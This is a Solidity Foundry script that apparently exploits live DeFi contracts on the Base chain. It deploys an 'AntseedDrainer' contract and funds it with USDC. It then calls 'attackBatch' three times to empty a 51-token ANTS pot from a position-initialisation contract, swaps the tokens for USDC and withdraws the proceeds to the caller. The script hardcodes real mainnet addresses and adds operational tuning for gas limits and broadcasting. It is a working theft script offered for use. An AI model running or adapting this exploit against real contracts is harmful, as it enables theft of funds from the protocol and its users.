// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {AntseedDrainer, IERC20, IPositionInit, IStaking, ISellerPools} from "../src/AntseedDrainer.sol";

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

/// @notice Run:  forge script script/Drain.s.sol:DrainScript --rpc-url "$RPC_URL" [-vvvv] [--broadcast]
///         Reads PRIVATE_KEY from env; dry-run by default (do NOT pass --broadcast unless confirmed).
contract DrainScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IERC20 constant ANTS = IERC20(0xa87EE81b2C0Bc659307ca2D9ffdC38514DD85263);
    address constant POSITION_INIT = 0xB68AD13b681319fcEB6b0A640c2fd96C0138CBc8;
    address constant LEGACY_STAKING = 0x3652E6B22919bd322A25723B94BB207602E5c8e6;
    address constant SELLER_POOLS = 0x8Bf4d39AA13F3CB03F87D9500767fBc4D0940652;

    uint256 constant LOOPS_PER_BATCH = 17; // dry-run gas limit ~25.3M per batch < Base 40M block limit
    uint256 constant MIN_USDC_OUT = 7_500_000; // 7.50 USDC floor (expected ~7.65)

    function run() external {
        require(block.chainid == 8453, "wrong chain id (need Base 8453)");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);

        // ---- on-chain preflight at current state ----
        require(ANTS.balanceOf(POSITION_INIT) == 51e18, "pot != 51 ANTS");
        require(IPositionInit(POSITION_INIT).remainingInits() == 51, "remainingInits != 51");
        require(IPositionInit(POSITION_INIT).initAmount() == 1e18, "initAmount changed");
        require(IPositionInit(POSITION_INIT).initEndEpoch() == 126, "initEndEpoch changed");
        require(ISellerPools(SELLER_POOLS).currentEpoch() == 36, "epoch changed");
        require(IStaking(LEGACY_STAKING).slashing() == address(0), "slashing enabled");

        vm.startBroadcast(pk);
        AntseedDrainer drainer = new AntseedDrainer();
        require(USDC.transfer(address(drainer), 10_000_000), "USDC transfer failed (fund sender with 10 USDC)");
        drainer.attackBatch(LOOPS_PER_BATCH);
        drainer.attackBatch(LOOPS_PER_BATCH);
        drainer.attackBatch(LOOPS_PER_BATCH);
        uint256 out = drainer.sellAnts(MIN_USDC_OUT);
        require(out >= MIN_USDC_OUT, "USDC out below floor");
        drainer.withdrawAll(sender);
        vm.stopBroadcast();
    }
}
